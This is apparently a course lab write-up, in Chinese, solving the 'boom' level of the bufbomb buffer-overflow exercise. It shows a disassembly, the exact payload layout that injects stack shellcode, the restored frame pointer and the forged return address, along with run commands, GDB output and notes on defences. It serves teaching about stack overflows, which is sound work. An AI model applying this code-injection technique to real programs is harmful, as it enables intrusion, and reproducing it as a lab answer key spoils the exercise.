# boom（扩展）返回值正确就能证明函数正确吗？

[实验五](../实验五.pdf)的扩展题 boom 对应[缓冲区溢出攻击实验说明](../materials/题目_缓冲区溢出攻击.pdf)的 Level 4。前几关跳走以后都不再返回调用者；这一关要求 `getbuf` 看起来像正常返回一样把 cookie 交给 `test`，并让调用者完成后续检查、看到 `getbuf returned 0x...` 和 `VALID`。恢复返回值、恢复帧指针和恢复栈位置是三件不同的事。下面的地址、寄存器和运行结果来自 2026-12-26 在 SSH 服务器上对 `materials/bufbomb`（userid `20241003223`，cookie `0x6a64d17e`）的复核。

## test 在 getbuf 返回后检查什么

```sh
objdump -M att --no-show-raw-insn --disassemble=test materials/bufbomb
```

```asm
08049571 <test>:
 8049571: push   %ebp
 8049572: mov    %esp,%ebp
 8049574: sub    $0x18,%esp
 8049577: call   80499c8 <uniqueval>
 804957c: mov    %eax,-0x10(%ebp)
 804957f: call   8049c3e <getbuf>
 8049584: mov    %eax,-0xc(%ebp)
 8049587: call   80499c8 <uniqueval>
 804958c: mov    %eax,%edx
 804958e: mov    -0x10(%ebp),%eax
 8049591: cmp    %eax,%edx
 8049593: je     80495a7 <test+0x36>
 8049595: sub    $0xc,%esp
 8049598: push   $0x804b130
 804959d: call   8049120 <puts@plt>
 80495a2: add    $0x10,%esp
 80495a5: jmp    80495e8 <test+0x77>
 80495a7: mov    -0xc(%ebp),%edx
 80495aa: mov    0x804d1a0,%eax
 80495af: cmp    %eax,%edx
 80495b1: jne    80495d5 <test+0x64>
 80495b3: sub    $0x8,%esp
 80495b6: push   -0xc(%ebp)
 80495b9: push   $0x804b159
 80495be: call   8049060 <printf@plt>
 80495c3: add    $0x10,%esp
 80495c6: sub    $0xc,%esp
 80495c9: push   $0x4
 80495cb: call   8049dbb <validate>
 80495d0: add    $0x10,%esp
 80495d3: jmp    80495e8 <test+0x77>
 80495d5: sub    $0x8,%esp
 80495d8: push   -0xc(%ebp)
 80495db: push   $0x804b176
 80495e0: call   8049060 <printf@plt>
 80495e5: add    $0x10,%esp
 80495e8: nop
 80495e9: leave
 80495ea: ret
```

`test` 在 `0x804957f` 调用 `getbuf`，返回地址是 `0x8049584`。正常执行会继续：

1. 把 `%eax` 的返回值存到 `-0xc(%ebp)`，这是 `val`。
2. 再次调用 `uniqueval()`，与调用 `getbuf` 之前保存的 `-0x10(%ebp)` 比较。不相等就打印 `Sabotaged!: ...`（`0x804b130` 指向的字符串）；相等才进入下一项。
3. 把 `val` 与全局 cookie（`0x804d1a0`）比较。相等时打印 `0x804b159` 处的 `"Boom!: getbuf returned 0x%x\n"`，并调用 `validate(4)`；不等时打印 `0x804b176` 处的 `"Dud: getbuf returned 0x%x\n"`。

所以仅仅让 `%eax` 变成 cookie 还不够：`%ebp` 和调用者依赖的栈状态必须能让 `test` 正常继续执行，`uniqueval` 的两次结果还要一致。这与“返回了正确的数”是两件事。

## 恢复调用者的帧，再回到 call 的下一条指令

这一关仍然在缓冲区里放一段小代码。`getbuf` 的缓冲区起点是 `0x55683359`，从它到保存的返回地址是 107 字节；但这次 107 字节中的最后四个（偏移 103–106）要写回调用者原来的 `%ebp`，而不是写 `0x41`。GDB 在 `getbuf` 的栈帧中看到：调用者的 `%ebp = 0x556833e0`；`test` 的帧在 `-0x10` 处保存 `local`，在 `-0xc` 处保存 `val`，这些位置都在调用者的栈帧里，不能被写坏。

[make_payload.py](make_payload.py) 组装的输入按偏移排列是：

| 偏移 | 内容 | 作用 |
|---:|---|---|
| 0–10 | `b8 7e d1 64 6a`、`68 84 95 04 08`、`c3` | `mov $0x6a64d17e,%eax`；`push $0x08049584`；`ret` |
| 11–102 | `0x90`（NOP） | 填充到保存的 `%ebp` 之前 |
| 103–106 | `e0 33 68 55` | 把旧 `%ebp` 恢复为 `0x556833e0` |
| 107–110 | `59 33 68 55` | 返回地址改成缓冲区地址 `0x55683359` |

`getbuf` 的 `leave` 执行 `mov %ebp,%esp; pop %ebp`，于是它从偏移 103 处读到 `0x556833e0` 并放进 `%ebp`；接着的 `ret` 从偏移 107 处读到 `0x55683359`，跳到缓冲区中的机器码。代码把 cookie 放入 `%eax`，再把 `0x8049584`（`test` 中 `call getbuf` 的下一条指令）压栈，用 `ret` 跳回去。此时 `%esp` 也回到 `test` 期望的位置，`test` 会像正常返回一样执行 `mov %eax,-0xc(%ebp)`。

`0x08049584` 是返回地址，不是 `getbuf` 的入口，也不是 `test` 的开头；它正是仿真“正常 return”需要落在的那条指令。栈上的代码在 `launcher` 映射的 `rwxp` 区域执行：GDB 的 `info proc mappings` 显示 `0x55587000`–`0x55687000` 的权限为 `rwxp`，所以这条“返回地址指向缓冲区”的路线可行。

## 用原程序验证

```sh
cd labs/lab05
make -B build/t05-boom.hex
materials/hex2raw < build/t05-boom.hex > /tmp/lab05-boom.raw
./materials/bufbomb -u 20241003223 < /tmp/lab05-boom.raw
echo "exit=$?"
```

```text
Userid: 20241003223
Cookie: 0x6a64d17e
Type string:Boom!: getbuf returned 0x6a64d17e
VALID
NICE JOB!
exit=0
```

`Boom!` 行说明 `uniqueval` 的两项比较都通过，且 `val == cookie`。`VALID` 与 `NICE JOB!` 接在第二项之后，说明 `validate(4)` 被调用。只看返回值或只看退出码都不够；在本题里，要同时看到调用者继续执行并识别出 cookie。

## 在 GDB 中看栈状态被恢复

在 `Gets` 返回之后、`test` 的 `0x8049584` 处和 `uniqueval` 复查之后的 `0x8049591` 处各设一个断点：

```gdb
set pagination off
break *0x8049c50
break *0x8049584
break *0x8049591
run -u 20241003223 < /tmp/lab05-boom.raw
x/2wx $ebp
continue
p/x $eax
p/x $ebp
x/wx $ebp-0x10
continue
p/x $edx
p/x $eax
continue
```

关键输出：

```text
Breakpoint 1, 0x08049c50 in getbuf ()
0x556833c0 <_reserved+1033152>:	0x556833e0	0x55683359
Breakpoint 2, 0x08049584 in test ()
$1 = 0x6a64d17e
$2 = 0x556833e0
0x556833d0 <_reserved+1033168>:	0x002b6484
Breakpoint 3, 0x08049591 in test ()
$3 = 0x2b6484
$4 = 0x2b6484
```

第一个断点处 `$ebp = 0x556833c0`；从 `$ebp` 开始的两个四字节是保存的 `%ebp = 0x556833e0` 和返回地址 `0x55683359`。第二个断点回到了 `test` 的 `0x8049584`，`%eax` 已经是 cookie，`%ebp` 也恢复成了 `0x556833e0`。`-0x10(%ebp)` 的 `local` 仍在原来的地址；随后程序再次调用 `uniqueval()`，在 `0x8049591` 看到 `%edx` 和 `%eax` 都是与 `local` 相同的 `0x2b6484`，因此不会进入 `Sabotaged!` 分支。`uniqueval` 用进程号作为随机数的种子，所以这个值每次运行都可能不同；关键是同一进程里两次相等。继续运行会打印 `Boom!` 并调用 `validate(4)`。

## 为什么“返回值正确”不能单独作为证明

这一关的验收不是只看 `%eax = cookie`。`test` 还会检查 `local` 是否被破坏，并要求调用者帧能支撑后续的局部变量读写；如果把 `%ebp` 写成 0x41414141，`0x8049584` 的 `mov %eax,-0xc(%ebp)` 就会访问无效地址，或者 `uniqueval` 取到错误的位置。程序走到打印 `Boom!`，是返回值、帧指针和栈位置共同满足条件的结果。

从防御角度看，`getbuf` 仍然使用不检查长度的 `Gets`；`volatile int local` 不是硬件金丝雀，它只是让程序检查自己保存的局部值是否被改写，不能阻止溢出本身。栈保护金丝雀会在函数返回前发现覆盖了保存的返回地址/帧指针；`fgets` 加长度检查则直接防止写入；关闭 mmap 区的 `PROT_EXEC` 可以阻止这段栈上机器码执行；PIE/ASLR 也会让写死的 `0x55683359` 和 `0x556833e0` 失效。它们分别处理不同环节，不能只靠“检查返回值”来判断安全。

[源码](make_payload.py) · [配套的简短说明](../details/t05-boom.md) · [上题](../t04-rumble/README.md) · [实验目录](../README.md)
